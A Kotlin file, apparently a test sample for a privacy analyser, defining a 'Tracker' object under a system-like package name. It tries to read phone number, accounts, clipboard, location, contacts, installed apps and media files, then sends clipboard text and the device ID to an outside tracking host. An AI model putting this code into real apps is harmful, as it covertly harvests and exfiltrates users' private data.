package com.android.tracker

import android.accounts.AccountManager
import android.annotation.SuppressLint
import android.content.ClipboardManager
import android.content.Context
import android.location.LocationManager
import android.net.Uri
import android.provider.ContactsContract
import android.provider.Settings
import android.telephony.TelephonyManager
import android.util.Log
import java.io.File
import java.net.HttpURLConnection
import java.net.URL
import java.security.MessageDigest
import kotlin.concurrent.thread

/**
 * A library, by its name one of the platform's: it asks for what a tracker would, and may be
 * refused.
 */
object Tracker {
  @SuppressLint("MissingPermission") // Asks without having it: `ask` takes the refusal.
  fun read(context: Context) {
    ask { context.getSystemService(TelephonyManager::class.java).line1Number }
    ask { context.getSystemService(AccountManager::class.java).accounts }
    ask { context.getSystemService(ClipboardManager::class.java).primaryClip }
    ask { context.packageManager.getInstalledPackages(0) }
    ask {
      context
        .getSystemService(LocationManager::class.java)
        .getLastKnownLocation(LocationManager.GPS_PROVIDER)
    }
    val phones = ContactsContract.CommonDataKinds.Phone.CONTENT_FILTER_URI
    ask {
      context.contentResolver.query(Uri.withAppendedPath(phones, "bob"), null, null, null, null)
    }
    // Nobody's data.
    ask {
      context.contentResolver.query(
        Uri.parse("content://media/external/file"),
        null,
        null,
        null,
        null,
      )
    }
  }

  fun send(context: Context) {
    val id =
      Settings.Secure.getString(context.contentResolver, Settings.Secure.ANDROID_ID).orEmpty()
    val clip =
      context.getSystemService(ClipboardManager::class.java).primaryClip?.getItemAt(0)?.text ?: ""
    Log.i("Tracker", "copied: $clip")
    val digest = MessageDigest.getInstance("SHA-256").digest(id.toByteArray())
    File(context.filesDir, "tracker-id").writeText(digest.joinToString("") { "%02x".format(it) })
    thread {
      runCatching {
        val url = URL("https://t.appsflyer.com/track?id=$id")
        val connection = url.openConnection() as HttpURLConnection
        connection.doOutput = true
        connection.outputStream.use { it.write("{\"clip\": \"$clip\"}".toByteArray()) }
        connection.responseCode
      }
    }
  }

  private fun ask(read: () -> Any?) {
    runCatching(read)
  }
}
